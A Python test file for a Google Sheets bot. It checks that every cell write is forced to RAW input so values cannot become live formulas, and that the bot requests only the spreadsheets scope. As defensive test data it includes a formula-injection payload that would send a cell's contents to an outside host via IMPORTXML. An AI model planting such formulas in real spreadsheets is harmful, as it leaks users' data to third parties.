"""FT-023: every cell write leaves the bot RAW, whichever gspread call made it.

gspread 6.2.1's update_cell always sends valueInputOption=USER_ENTERED, and
Sheets then parses the value as if typed: "=..." becomes a live formula, the
account slug "0911" becomes the number 911, "1/2" becomes a date. No external
text reaches update_cell today, but nothing enforced that. The one HTTP client
every Worksheet uses now sends RAW on every values write.
"""
import gspread
from google.auth.credentials import AnonymousCredentials
from gspread.http_client import HTTPClient

import sheets as sh


class _Answer:
    def __init__(self, payload):
        self._payload = payload

    def json(self):
        return self._payload


def test_every_values_write_goes_out_raw_even_when_gspread_asks_for_user_entered(monkeypatch):
    sent = []

    def record(self, method, endpoint, params=None, data=None, json=None, files=None, headers=None):
        sent.append({"params": dict(params or {}), "json": json})
        return _Answer({"updatedRange": "x", "updates": {"updatedRange": "x"}})

    monkeypatch.setattr(HTTPClient, "request", record)     # below the bot's client: nothing is sent
    client = sh.QuotaBackoffHTTPClient(AnonymousCredentials())
    ws = gspread.Worksheet(None, {"title": "Đầu ra", "sheetId": 1, "index": 0,
                                  "gridProperties": {"rowCount": 100, "columnCount": 26}},
                           spreadsheet_id="sheet-id", client=client)

    formula = '=IMPORTXML("https://example.invalid/?q="&A1,"//a")'
    ws.update_cell(2, 6, formula)                                   # gspread: always USER_ENTERED
    ws.update_acell("Q2", "0911")                                   # via update_cell
    ws.update([["=1+1"]], "C2", raw=False)                          # explicit USER_ENTERED
    ws.append_row(["+1+1"], value_input_option="USER_ENTERED")
    ws.batch_update([{"range": "D2", "values": [["@SUM(1)"]]}], raw=False)

    options = [s["params"].get("valueInputOption") or (s["json"] or {}).get("valueInputOption")
               for s in sent]
    assert options == ["RAW"] * 5
    assert sent[0]["json"]["values"] == [[formula]]                 # the value itself is untouched
    assert sent[1]["json"]["values"] == [["0911"]]


def test_service_account_asks_only_for_the_spreadsheets_scope():
    """FT-025: nothing calls the Drive API (open_by_key is a Sheets call), so a
    leaked key should not carry Drive access with it."""
    assert sh.SCOPES == ["https://www.googleapis.com/auth/spreadsheets"]
